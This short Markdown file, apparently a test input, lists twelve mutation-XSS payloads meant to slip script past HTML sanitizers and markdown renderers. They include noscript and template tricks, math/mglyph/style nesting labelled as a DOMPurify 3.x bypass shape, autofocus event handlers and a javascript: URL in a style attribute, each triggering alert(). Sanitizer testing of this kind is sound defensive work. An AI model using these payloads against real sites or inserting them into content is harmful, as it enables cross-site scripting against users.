## mXSS Test

noscript:
<noscript><img src=x onerror=alert(1)></noscript>

template in select:
<select><template><img src=x onerror=alert(2)></template></select>

nested template:
<template><img src=x onerror=alert(3)></template>

xmp (not in tagfilter):
<listing><img src=x onerror=alert(4)></listing>

self-close abuse:
<p/id="</p><img src=x onerror=alert(5)>">

mglyph in math:
<math><mtext><mglyph><svg><mtext><style><img src=x onerror=alert(6)></style></mtext></svg></mglyph></mtext></math>

DOMPurify 3.x bypass shape:
<form><math><mtext></form><form><mglyph><svg><mtext><style><img src=x onerror=alert(7)></style></mtext></svg></mglyph></form>

details nesting:
<details open><summary><a id="user-content-x" href="x" tabindex="1"></a></summary><img src=x onerror=alert(8)></details>

noscript with encoding:
<noscript><p title="</noscript><img src=x onerror=alert(9)>">

button:
<button onfocus=alert(10) autofocus>click</button>

keygen:
<keygen onfocus=alert(11) autofocus>

table mXSS:
<table><colgroup><col style="background:url(javascript:alert(12))"><col></colgroup></table>
